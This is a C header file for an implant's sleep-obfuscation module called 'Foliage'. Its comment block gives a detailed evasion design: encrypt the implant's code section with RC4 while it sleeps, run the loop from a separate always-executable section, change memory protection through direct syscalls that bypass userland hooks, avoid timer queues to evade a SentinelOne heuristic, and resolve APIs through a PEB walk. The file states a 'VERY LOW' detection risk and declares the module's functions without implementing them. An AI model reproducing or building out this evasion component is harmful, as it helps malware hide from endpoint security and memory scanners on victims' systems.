/**
 * Foliage Sleep — .tram Section Sleep Obfuscation (Module 4)
 *
 * Encrypts the implant's .text section during sleep using RC4
 * (SystemFunction032). The sleep engine executes from a dedicated
 * PE section (.tram) that is never encrypted, solving the DEP crash
 * that inline or heap-copy approaches suffer from.
 *
 * Architecture:
 *   .text  → RC4 encrypted, PAGE_READWRITE while sleeping
 *   .tram  → always PAGE_EXECUTE_READ, runs the encrypt/sleep/decrypt loop
 *   stack  → unchanged (params live here, not in .text)
 *   ntdll  → unchanged (NtProtect, NtWait resolve here)
 *   advapi → unchanged (SystemFunction032 resolves here)
 *
 * Flow:
 *   1. Parse PE headers → locate .text section (VirtualSize)
 *   2. Generate per-sleep random RC4 key (16 bytes, RDTSC + splitmix64)
 *   3. Jump to .tram: NtProtectVirtualMemory(.text → RW)  — direct syscall
 *   4.               SystemFunction032(.text, key)         — RC4 encrypt
 *   5.               NtWaitForSingleObject(event, ms)      — actual sleep
 *   6.               SystemFunction032(.text, key)         — RC4 decrypt
 *   7.               NtProtectVirtualMemory(.text → RX)   — direct syscall
 *   8. Return to .text (now executable again)
 *
 * Detection Risk: VERY LOW
 *   - No timer queue (SentinelOne heuristic bypass)
 *   - VirtualProtect via direct syscall (bypasses userland hooks)
 *   - .text is RC4 ciphertext during sleep (memory scanner evasion)
 *   - No RWX memory ever (W^X compliant)
 *
 * Dependencies:
 *   - Module 5 (PEB Resolver) for import-free API calls
 */

#ifndef FOLIAGE_SLEEP_H
#define FOLIAGE_SLEEP_H

#ifdef _WIN32

#ifdef __cplusplus
extern "C" {
#endif

/**
 * Initialize foliage sleep subsystem.
 * Locates .text section, resolves APIs via PEB walk.
 * Returns 1 on success, 0 on failure.
 */
int foliage_init(void);

/**
 * Perform obfuscated sleep.
 * Encrypts .text → spoofs stack → sleeps → decrypts → restores.
 *
 * @param ms  Sleep duration in milliseconds.
 */
void foliage_obfuscated_sleep(unsigned int ms);

/**
 * Clean up foliage resources (close event handle).
 */
void foliage_cleanup(void);

/**
 * Check if foliage is initialized and ready.
 */
int foliage_is_active(void);

#ifdef __cplusplus
}
#endif

#endif /* _WIN32 */
#endif /* FOLIAGE_SLEEP_H */
